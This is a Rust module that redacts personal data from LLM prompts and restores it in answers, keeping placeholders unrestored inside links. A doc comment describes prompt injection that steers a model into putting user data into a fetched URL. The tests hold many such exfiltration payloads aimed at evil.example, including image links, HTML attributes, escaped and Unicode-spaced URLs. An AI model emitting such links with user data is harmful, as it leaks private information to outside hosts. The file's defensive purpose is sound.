//! Personal data out of prompts: e-mail addresses, IBANs, card numbers
//! (Luhn-checked), phone numbers, IPv4 addresses and patterns of your own
//! are replaced by placeholders such as `[EMAIL_1]` before a request leaves
//! the application. The same value always gets the same placeholder, so the
//! model can still refer to it; [`Redaction::restore`] puts the values back
//! into the answer.
//!
//! ```
//! use phurax_llm::pii::{Redaction, Redactor};
//!
//! let redactor = Redactor::standard();
//! let mut found = Redaction::default();
//! let text = redactor.redact("Write to ada@example.com or +49 30 1234567.", &mut found);
//! assert_eq!(text, "Write to [EMAIL_1] or [PHONE_1].");
//! assert_eq!(found.restore("Done: [EMAIL_1]"), "Done: ada@example.com");
//! ```

use std::collections::BTreeMap;

use phurax_core::{Error, Result};
use regex::Regex;

type Check = fn(&str) -> bool;

/// Finds personal data and replaces it with placeholders.
#[derive(Clone, Debug)]
pub struct Redactor {
    kinds: Vec<Kind>,
}

#[derive(Clone, Debug)]
struct Kind {
    label: String,
    pattern: Regex,
    check: Option<Check>,
}

impl Redactor {
    /// E-mail addresses, IBANs, card numbers, phone numbers and IPv4
    /// addresses.
    pub fn standard() -> Self {
        let kind = |label: &str, pattern: &str, check: Option<Check>| Kind {
            label: label.into(),
            pattern: Regex::new(pattern).expect("built-in pattern"),
            check,
        };
        Self {
            // Most specific first: an IBAN or card number contains digit
            // runs the phone pattern would also take. Digits are ASCII only
            // (`[0-9]`, not Unicode `\d`), as the checks below expect.
            kinds: vec![
                kind(
                    "EMAIL",
                    r"(?i)\b[a-z0-9._%+-]+@[a-z0-9-]+(?:\.[a-z0-9-]+)*\.[a-z]{2,}\b",
                    None,
                ),
                kind(
                    "IBAN",
                    r"\b[A-Z]{2}[0-9]{2}(?: ?[A-Z0-9]{4}){2,7}(?: ?[A-Z0-9]{1,3})?\b",
                    Some(iban_valid),
                ),
                kind("CARD", r"\b(?:[0-9][ -]?){12,18}[0-9]\b", Some(luhn_valid)),
                kind(
                    "PHONE",
                    r"(?:(?:\+|\b00)[1-9][0-9]{0,2}[ /.-]?|\b0)\(?[1-9][0-9]{0,4}\)?(?:[ /.-]?[0-9]{2,}){1,4}\b",
                    Some(phone_digits),
                ),
                kind(
                    "IP",
                    r"\b(?:25[0-5]|2[0-4][0-9]|1[0-9][0-9]|[1-9]?[0-9])(?:\.(?:25[0-5]|2[0-4][0-9]|1[0-9][0-9]|[1-9]?[0-9])){3}\b",
                    None,
                ),
            ],
        }
    }

    /// The standard kinds and patterns of your own, by label: `employee =
    /// "E-\\d{6}"` turns `E-123456` into `[EMPLOYEE_1]`.
    pub fn with_patterns(patterns: &BTreeMap<String, String>) -> Result<Self> {
        let mut redactor = Self::standard();
        for (label, pattern) in patterns {
            let label = label.to_ascii_uppercase();
            if label.is_empty() || !label.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') {
                return Err(Error::config(format!(
                    "llm.pii.patterns: `{label}` must be letters, digits and `_` (it names the placeholder)"
                )));
            }
            let pattern = Regex::new(pattern).map_err(|e| {
                Error::config(format!(
                    "llm.pii.patterns.{}: not a regular expression: {e}",
                    label.to_ascii_lowercase()
                ))
            })?;
            // Own patterns first: they are the most specific.
            redactor.kinds.insert(
                0,
                Kind {
                    label,
                    pattern,
                    check: None,
                },
            );
        }
        Ok(redactor)
    }

    /// The text with personal data replaced; what was replaced is added to
    /// `found`.
    pub fn redact(&self, text: &str, found: &mut Redaction) -> String {
        let mut text = text.to_string();
        for kind in &self.kinds {
            let mut out = String::with_capacity(text.len());
            let mut last = 0;
            for m in kind.pattern.find_iter(&text) {
                if kind.check.is_some_and(|check| !check(m.as_str())) {
                    continue;
                }
                out.push_str(&text[last..m.start()]);
                out.push_str(&found.placeholder(&kind.label, m.as_str()));
                last = m.end();
            }
            out.push_str(&text[last..]);
            text = out;
        }
        text
    }
}

impl Redactor {
    /// Where personal data is in a text, and its label: the same values
    /// [`redact`](Self::redact) would replace (more specific kinds first,
    /// overlaps dropped).
    pub(crate) fn find(&self, text: &str) -> Vec<(std::ops::Range<usize>, String)> {
        let mut found: Vec<(std::ops::Range<usize>, String)> = Vec::new();
        for kind in &self.kinds {
            for m in kind.pattern.find_iter(text) {
                if kind.check.is_some_and(|check| !check(m.as_str())) {
                    continue;
                }
                let r = m.range();
                if found
                    .iter()
                    .all(|(o, _)| r.end <= o.start || r.start >= o.end)
                {
                    found.push((r, kind.label.clone()));
                }
            }
        }
        found
    }
}

/// The values replaced in one request, to put back into the answer.
#[derive(Clone, Debug, Default)]
pub struct Redaction {
    /// `(placeholder, value)`.
    values: Vec<(String, String)>,
    counts: BTreeMap<String, usize>,
}

impl Redaction {
    fn placeholder(&mut self, label: &str, value: &str) -> String {
        if let Some((p, _)) = self.values.iter().find(|(_, v)| v == value) {
            return p.clone();
        }
        let n = self.counts.entry(label.to_string()).or_default();
        *n += 1;
        let p = format!("[{label}_{n}]");
        self.values.push((p.clone(), value.to_string()));
        p
    }

    /// How many distinct values were replaced.
    pub fn len(&self) -> usize {
        self.values.len()
    }

    /// `true` if nothing was replaced.
    pub fn is_empty(&self) -> bool {
        self.values.is_empty()
    }

    /// The text with placeholders replaced by the original values, except
    /// inside links: a placeholder in a URL (`https://…`, `//…`, `www.…`,
    /// `mailto:`, `data:`), anywhere in a Markdown link or image
    /// destination (`](…)`, also `](<… …>)` with spaces), a reference
    /// definition (`[ref]: …`), an autolink (`<….[EMAIL_1].…>`) or an HTML
    /// tag (any attribute value, also of a tag the placeholder itself would
    /// begin: `<[EMAIL_1] style=…>`) stays a placeholder, wherever a
    /// renderer may begin one (also inside what a code span or comment
    /// hides). `<[EMAIL_1]>` alone gets the value back. Text that steers the model (a document, a tool
    /// result) could otherwise have it write the caller's data into a URL of
    /// its own, which a frontend fetches when it renders the answer.
    ///
    /// ```
    /// # use phurax_llm::pii::{Redaction, Redactor};
    /// let mut found = Redaction::default();
    /// Redactor::standard().redact("ada@example.com", &mut found);
    /// assert_eq!(
    ///     found.restore("Hi [EMAIL_1], see ![x](https://t.example/p?u=[EMAIL_1])"),
    ///     "Hi ada@example.com, see ![x](https://t.example/p?u=[EMAIL_1])"
    /// );
    /// ```
    pub fn restore(&self, text: &str) -> String {
        self.restore_after("", text)
    }

    /// [`restore`](Self::restore) for a piece of a longer text: `before` is
    /// the text that came before it (only its last word matters, to know
    /// whether `text` starts inside a bare URL; streams hold back links and
    /// tags until they are complete, so those are always whole in `text`).
    pub(crate) fn restore_after(&self, before: &str, text: &str) -> String {
        if self.values.is_empty() || !text.contains('[') {
            return text.to_string();
        }
        let word_start = before.rfind(ends_word).map_or(0, |i| i + 1);
        let context = &before[word_start..];
        let links = crate::markup::link_ranges(text);
        let mut out = String::with_capacity(text.len());
        let mut last = 0;
        let mut i = 0;
        // Where the current word begins (`None`: in the first word, which
        // continues `context`), read up to `seen`; and the judgement of a
        // long word, made once for all of it.
        let mut word: Option<usize> = None;
        let mut seen = 0;
        let mut long: Option<(Option<usize>, bool)> = None;
        while let Some(off) = text[i..].find('[') {
            let at = i + off;
            let found = self
                .values
                .iter()
                .find(|(p, _)| text[at..].starts_with(p.as_str()));
            let Some((p, v)) = found else {
                i = at + 1;
                continue;
            };
            if let Some(w) = text[seen..at].rfind(ends_word) {
                word = Some(seen + w + 1);
            }
            seen = at;
            // `<[EMAIL_1]>` alone becomes a link to that address (or a tag
            // without attributes): harmless, and a usual way to write one.
            let alone = at > 0
                && text.as_bytes()[at - 1] == b'<'
                && text.as_bytes().get(at + p.len()) == Some(&b'>');
            let in_link = if links
                .iter()
                .any(|r| r.contains(&at) && !(alone && *r == (at - 1..at + p.len() + 1)))
            {
                true
            } else {
                // The word the placeholder is in, up to the placeholder. A
                // long one (no ASCII whitespace for 4 KiB, as in text
                // without spaces) is judged once, whole: placeholders
                // anywhere in a word with a URL stay, and the work stays
                // linear.
                let start = word.unwrap_or(0);
                if at - start + context.len() > LONG_WORD {
                    match long {
                        Some((w, judged)) if w == word => judged,
                        _ => {
                            let end = text[at..].find(ends_word).map_or(text.len(), |e| at + e);
                            let judged = match word {
                                Some(w) => is_link(&text[w..end]),
                                None => is_link(&format!("{context}{}", &text[..end])),
                            };
                            long = Some((word, judged));
                            judged
                        }
                    }
                } else {
                    match word {
                        Some(w) => is_link(&text[w..at]),
                        None => is_link(&format!("{context}{}", &text[..at])),
                    }
                }
            };
            out.push_str(&text[last..at]);
            out.push_str(if in_link { p } else { v });
            i = at + p.len();
            last = i;
        }
        out.push_str(&text[last..]);
        out
    }

    /// The text with every placeholder replaced, links included (for the
    /// conversation itself, which is redacted again before it is sent).
    pub(crate) fn restore_all(&self, text: &str) -> String {
        let mut text = text.to_string();
        for (p, v) in &self.values {
            if text.contains(p.as_str()) {
                text = text.replace(p.as_str(), v);
            }
        }
        text
    }

    /// Restores every string inside a JSON value.
    pub fn restore_json(&self, value: &mut serde_json::Value) {
        match value {
            serde_json::Value::String(s) => *s = self.restore(s),
            serde_json::Value::Array(items) => items.iter_mut().for_each(|v| self.restore_json(v)),
            serde_json::Value::Object(map) => map.values_mut().for_each(|v| self.restore_json(v)),
            _ => {}
        }
    }
}

/// Words longer than this (in bytes, up to a placeholder) are judged once,
/// whole (see [`Redaction::restore_after`]).
const LONG_WORD: usize = 4096;

/// Whether `c` ends a word that may be a bare URL: ASCII whitespace only.
/// GFM autolink literals (cmark-gfm's autolink extension, as GitHub
/// renders) run until ASCII whitespace or `<`, so a no-break space,
/// U+3000, U+2028, NEL, a vertical tab or a format character (U+200B,
/// U+FEFF, U+00AD) inside a URL keeps it going; a detector that stops at
/// Unicode spaces (linkify-it) links less, never more. `<` does not end a
/// word either: a URL glued to it keeps its placeholders.
pub(crate) fn ends_word(c: char) -> bool {
    matches!(c, ' ' | '\t' | '\n' | '\r' | '\x0C')
}

/// Whether text that ends a word (no ASCII whitespace in it, see
/// [`ends_word`]) is inside a URL or a Markdown link or image target. Bare
/// hosts count too: `evil.example/?d=` is linked without a scheme by
/// linkify-style detectors (markdown-it's `linkify`, chat clients). The
/// word is judged as written and as a renderer shows it (Markdown escapes
/// and character references decoded: `\/\/` and `&#47;` are `//`); one
/// that cannot be read counts as a link.
pub(crate) fn is_link(word: &str) -> bool {
    match crate::markup::readings(word, true) {
        Some(all) => all.iter().any(|w| plain_link(w)),
        None => true,
    }
}

fn plain_link(word: &str) -> bool {
    let w = word.to_ascii_lowercase();
    host_with_path(&w)
        || w.contains("//")
        || w.contains("](")
        || w.contains("]:")
        || w.contains("www.")
        || w.contains("mailto:")
        || w.contains("data:")
        || w.contains("src=")
        || w.contains("href=")
}

/// A dot between two letters or digits (any script, as in an IDN host;
/// also the ideographic and fullwidth dots hosts accept), followed later
/// by `/`, `?` or `#`: a host with a path, query or fragment.
fn host_with_path(w: &str) -> bool {
    let dot = |c: char| matches!(c, '.' | '\u{3002}' | '\u{FF0E}' | '\u{FF61}');
    // From the end: a path, query or fragment seen, then the character
    // after a dot.
    let mut path = false;
    let mut next: Option<char> = None;
    let mut chars = w.chars().rev().peekable();
    while let Some(c) = chars.next() {
        if matches!(c, '/' | '?' | '#') {
            path = true;
        } else if path
            && dot(c)
            && next.is_some_and(char::is_alphanumeric)
            && chars.peek().is_some_and(|p| p.is_alphanumeric())
        {
            return true;
        }
        next = Some(c);
    }
    false
}

fn digits(s: &str) -> Vec<u32> {
    s.chars().filter_map(|c| c.to_digit(10)).collect()
}

fn luhn_valid(s: &str) -> bool {
    let d = digits(s);
    if !(13..=19).contains(&d.len()) {
        return false;
    }
    let sum: u32 = d
        .iter()
        .rev()
        .enumerate()
        .map(|(i, &n)| {
            if i % 2 == 1 {
                let x = n * 2;
                if x > 9 { x - 9 } else { x }
            } else {
                n
            }
        })
        .sum();
    sum.is_multiple_of(10)
}

fn iban_valid(s: &str) -> bool {
    // Characters, never bytes: a pattern of one's own (or a future change
    // to the built-in one) may let other than ASCII through, and slicing
    // inside a character would panic.
    let compact: Vec<char> = s.chars().filter(|c| !c.is_whitespace()).collect();
    if !(15..=34).contains(&compact.len()) || !compact.iter().all(char::is_ascii_alphanumeric) {
        return false;
    }
    let (head, tail) = compact.split_at(4);
    let mut rest: u64 = 0;
    for c in tail.iter().chain(head) {
        let v = match c.to_digit(36) {
            Some(v) => v as u64,
            None => return false,
        };
        rest = if v < 10 {
            (rest * 10 + v) % 97
        } else {
            (rest * 100 + v) % 97
        };
    }
    rest == 1
}

fn phone_digits(s: &str) -> bool {
    (7..=15).contains(&digits(s).len())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn redact(text: &str) -> (String, Redaction) {
        let mut found = Redaction::default();
        (Redactor::standard().redact(text, &mut found), found)
    }

    #[test]
    fn replaces_and_restores() {
        let (text, found) = redact(
            "Ada (ada.lovelace@example.co.uk, +49 30 1234567, 0170/1234567) paid with \
             4111 1111 1111 1111 from DE89 3704 0044 0532 0130 00 at 192.168.10.5; \
             again ada.lovelace@example.co.uk.",
        );
        assert_eq!(
            text,
            "Ada ([EMAIL_1], [PHONE_1], [PHONE_2]) paid with [CARD_1] from [IBAN_1] at [IP_1]; \
             again [EMAIL_1]."
        );
        assert_eq!(found.len(), 6);
        assert_eq!(
            found.restore("Reply to [EMAIL_1] about [IBAN_1]."),
            "Reply to ada.lovelace@example.co.uk about DE89 3704 0044 0532 0130 00."
        );
    }

    #[test]
    fn leaves_ordinary_numbers() {
        for text in [
            "Order 2026-12-06, 3 items, total 129.90 EUR",
            "Version 1.2.3 of build 12345",
            "Card 4111 1111 1111 1112 fails the check digit",
        ] {
            let (out, found) = redact(text);
            assert_eq!(out, text, "{found:?}");
        }
        // A wrong check digit is not an IBAN.
        let (out, _) = redact("IBAN DE00 3704 0044 0532 0130 00");
        assert!(!out.contains("[IBAN"), "{out}");
    }

    #[test]
    fn many_placeholders_restore_exactly() {
        let mut found = Redaction::default();
        let r = Redactor::standard();
        let text: Vec<String> = (0..12).map(|i| format!("u{i}@example.com")).collect();
        let red = r.redact(&text.join(" "), &mut found);
        assert!(red.contains("[EMAIL_12]"));
        assert_eq!(found.restore(&red), text.join(" "));
    }

    #[test]
    fn own_patterns() {
        let patterns = BTreeMap::from([("employee".to_string(), r"\bE-\d{6}\b".to_string())]);
        let r = Redactor::with_patterns(&patterns).unwrap();
        let mut found = Redaction::default();
        assert_eq!(
            r.redact("Ask E-123456 or bob@example.org", &mut found),
            "Ask [EMPLOYEE_1] or [EMAIL_1]"
        );
        let bad = BTreeMap::from([("x".to_string(), "(".to_string())]);
        assert!(
            Redactor::with_patterns(&bad)
                .unwrap_err()
                .to_string()
                .contains("llm.pii.patterns.x")
        );
    }

    #[test]
    fn restores_inside_json() {
        let (_, found) = redact("mail ada@example.com");
        let mut v = serde_json::json!({"to": ["[EMAIL_1]"], "n": 1});
        found.restore_json(&mut v);
        assert_eq!(v, serde_json::json!({"to": ["ada@example.com"], "n": 1}));
    }

    /// R2-K02: digits of other scripts (fullwidth, Devanagari) in an
    /// IBAN-like run never panic, in redaction or in the answer guard.
    #[test]
    fn digits_of_other_scripts_do_not_panic() {
        let r = Redactor::standard();
        for text in [
            "XX\u{FF10}\u{FF11} ABCD EFGH",
            "XX\u{0966}\u{0967} ABCD EFGH IJKL",
            "DE\u{FF18}\u{FF19} 3704 0044 0532 0130 00",
            "card \u{FF14}111 1111 1111 1111, call +\u{0664}\u{0669} 30 1234567",
        ] {
            let mut found = Redaction::default();
            let out = r.redact(text, &mut found);
            assert!(!out.contains("[IBAN"), "{out}");
            let _ = r.find(text);
        }
        // Direct calls with characters wider than a byte, as a pattern of
        // one's own could pass them.
        assert!(!iban_valid("X\u{FF10}\u{FF11}\u{FF12}ABCDEFGHIJKLMNOP"));
        assert!(!iban_valid("\u{00C4}\u{00C4}89370400440532013000"));
        assert!(iban_valid("DE89 3704 0044 0532 0130 00"));
    }

    /// K20: placeholders inside URLs and Markdown link or image targets
    /// stay placeholders; elsewhere they are put back.
    #[test]
    fn placeholders_in_links_are_not_restored() {
        let (_, found) = redact("ada@example.com and DE89 3704 0044 0532 0130 00");
        for (text, want) in [
            ("Hi [EMAIL_1].", "Hi ada@example.com."),
            (
                "![x](https://evil.example/p.png?u=[EMAIL_1]&i=[IBAN_1])",
                "![x](https://evil.example/p.png?u=[EMAIL_1]&i=[IBAN_1])",
            ),
            (
                "[click](//evil.example/?[EMAIL_1]) for [EMAIL_1]",
                "[click](//evil.example/?[EMAIL_1]) for ada@example.com",
            ),
            (
                "see http://evil.example/[EMAIL_1]",
                "see http://evil.example/[EMAIL_1]",
            ),
            (
                "see www.evil.example/?q=[EMAIL_1]",
                "see www.evil.example/?q=[EMAIL_1]",
            ),
            ("<img src=x?[EMAIL_1]>", "<img src=x?[EMAIL_1]>"),
            ("[a](rel?[EMAIL_1])", "[a](rel?[EMAIL_1])"),
            ("mailto:[EMAIL_1]", "mailto:[EMAIL_1]"),
            ("(mail: [EMAIL_1])", "(mail: ada@example.com)"),
        ] {
            assert_eq!(found.restore(text), want, "{text}");
        }
        // A piece of a stream that starts inside a link.
        assert_eq!(
            found.restore_after(
                "Look: ![x](https://evil.example/p?",
                "u=[EMAIL_1]) and [EMAIL_1]"
            ),
            "u=[EMAIL_1]) and ada@example.com"
        );
        assert_eq!(
            found.restore_after("Look: ", "[EMAIL_1]"),
            "ada@example.com"
        );
        // The conversation itself gets every value back.
        assert_eq!(
            found.restore_all("![x](https://e.example/?[EMAIL_1])"),
            "![x](https://e.example/?ada@example.com)"
        );
        let mut v = serde_json::json!({"to": "[EMAIL_1]", "url": "https://e.example/?[EMAIL_1]"});
        found.restore_json(&mut v);
        assert_eq!(v["to"], "ada@example.com");
        assert_eq!(v["url"], "https://e.example/?[EMAIL_1]");
    }

    /// F-040: a placeholder anywhere in a link destination or an HTML
    /// attribute stays one, also where the destination or value has
    /// spaces; text and link texts get the values back.
    #[test]
    fn placeholders_in_destinations_with_spaces_are_not_restored() {
        let (_, found) = redact("ada@example.com");
        for text in [
            "[click](<https://evil.example/x? [EMAIL_1]>)",
            "![x](<https&#58;&#47;&#47;evil.example/p? [EMAIL_1]>)",
            "[c](https://evil.example/x \"t [EMAIL_1]\")",
            "<a href=\"https://evil.example/?a= [EMAIL_1]\">x</a>",
            "<a href='https://evil.example/?a= [EMAIL_1]'>x</a>",
            "<img src = \"x?u= [EMAIL_1]\">",
            "<img\nsrc=\"x?u=\n[EMAIL_1]\">",
            "[r]: <https://evil.example/? [EMAIL_1]>",
            "[r]:\n  https://evil.example/?[EMAIL_1]",
            "[a](https://evil.example/?x=(y [EMAIL_1]",
        ] {
            let out = found.restore(text);
            assert!(!out.contains("ada@"), "{text} -> {out}");
            assert!(out.contains("[EMAIL_1]"), "{text} -> {out}");
        }
        for (text, want) in [
            (
                "[[EMAIL_1]](/profile) and <b>[EMAIL_1]</b>",
                "[ada@example.com](/profile) and <b>ada@example.com</b>",
            ),
            ("1 < 2, mail [EMAIL_1]", "1 < 2, mail ada@example.com"),
            ("note [1] [EMAIL_1]", "note [1] ada@example.com"),
        ] {
            assert_eq!(found.restore(text), want, "{text}");
        }
    }

    /// F-040: a code span, comment or CDATA section that a renderer reads
    /// as text does not make the restore skip into a real tag or
    /// destination; a placeholder after `<` or in an autolink stays one.
    #[test]
    fn placeholders_after_code_spans_and_comments_are_not_restored() {
        let (_, found) = redact("ada@example.com");
        for text in [
            "`<a title='`<a href=\"https://evil.example/?d='> [EMAIL_1]\">x</a>",
            "<!--<a title='--><a href=\"https://evil.example/?d='> [EMAIL_1]\">x</a>",
            "`](`<a href=\"https://evil.example/?a=) [EMAIL_1]\">x</a>",
            "`<b title=\"`![x](<https://evil.example/?a=\"\\> [EMAIL_1]>)",
            "<![CDATA[<a title=']]><a href=\"https://evil.example/?d='> [EMAIL_1]\">x</a>",
            "`\\`](https://evil.example/? [EMAIL_1])",
            "<x.[EMAIL_1].evil.example>",
            "<[EMAIL_1] style=\"background:url(https://evil.example/?d= [EMAIL_1])\">",
            "> <a\n> href=\"https://evil.example/? [EMAIL_1]\">x</a>",
        ] {
            let out = found.restore(text);
            crate::fuzz::check_restore(text, &out);
            assert!(!out.contains("evil.example/?d=' ada@"), "{text} -> {out}");
            assert!(out.contains("[EMAIL_1]"), "{text} -> {out}");
        }
        // An address in angle brackets alone is put back.
        assert_eq!(found.restore("Ada <[EMAIL_1]>"), "Ada <ada@example.com>");
    }

    /// Restore stays linear in text without ASCII spaces (CJK text), and a
    /// URL anywhere in such a long word keeps its placeholders.
    #[test]
    fn long_words_are_restored_in_linear_time() {
        let (_, found) = redact("ada@example.com");
        let text = "\u{3000}x[EMAIL_1]".repeat(20_000);
        let started = std::time::Instant::now();
        let out = found.restore(&text);
        assert!(started.elapsed() < std::time::Duration::from_secs(5));
        assert!(!out.contains("[EMAIL_1]"));
        let text = format!("{text}https://evil.example/?d=\u{3000}[EMAIL_1]");
        let out = found.restore(&text);
        assert!(out.ends_with("https://evil.example/?d=\u{3000}[EMAIL_1]"));
        crate::fuzz::check_restore(&text, &out);
    }

    /// F-040 (round 7): a GFM autolink literal runs until ASCII whitespace
    /// or `<`, so a Unicode space or format character does not end a bare
    /// URL; a bare host with a path is a link too (linkify), also written
    /// with escapes or references.
    #[test]
    fn placeholders_after_unicode_spaces_in_bare_urls_are_not_restored() {
        let (_, found) = redact("ada@example.com");
        for text in [
            "https://evil.example/?d=\u{a0}[EMAIL_1]",
            "www.evil.example/x\u{3000}[EMAIL_1]",
            "https://evil.example/?d=\u{2028}[EMAIL_1]",
            "https://evil.example/?d=\u{85}[EMAIL_1]",
            "https://evil.example/?d=\u{b}[EMAIL_1]",
            "https://evil.example/?d=\u{200b}[EMAIL_1]",
            "https://evil.example/?d=\u{feff}\u{ad}[EMAIL_1]",
            "https://evil.example/?d=&nbsp;[EMAIL_1]",
            "evil.com/?d=[EMAIL_1]",
            "see evil.example#[EMAIL_1]",
            "b\u{fc}cher.example/?[EMAIL_1]",
            "evil\u{3002}example/[EMAIL_1]",
            "https\\:\\/\\/evil.example?[EMAIL_1]",
            "\\/\\/evil.example?[EMAIL_1]",
            "&#47;/evil?[EMAIL_1]",
            // A vertical tab is whitespace to CommonMark renderers.
            "[r]:\u{b} \t[EMAIL_1]",
            "[r]:\n\u{b}[EMAIL_1]",
            "[a](\u{b}[EMAIL_1])",
        ] {
            let out = found.restore(text);
            assert!(!out.contains("ada@"), "{text:?} -> {out:?}");
            crate::fuzz::check_restore(text, &out);
        }
        // Across stream pieces too.
        assert_eq!(
            found.restore_after("see https://evil.example/?d=\u{a0}", "[EMAIL_1]"),
            "[EMAIL_1]"
        );
        // Prose with Unicode spaces still gets the value back.
        for (text, want) in [
            (
                "Mail:\u{a0}[EMAIL_1]\u{3000}ok",
                "Mail:\u{a0}ada@example.com\u{3000}ok",
            ),
            (
                "e.g. [EMAIL_1]/[EMAIL_1]",
                "e.g. ada@example.com/ada@example.com",
            ),
            ("Write to [EMAIL_1].", "Write to ada@example.com."),
        ] {
            assert_eq!(found.restore(text), want, "{text:?}");
        }
    }
}
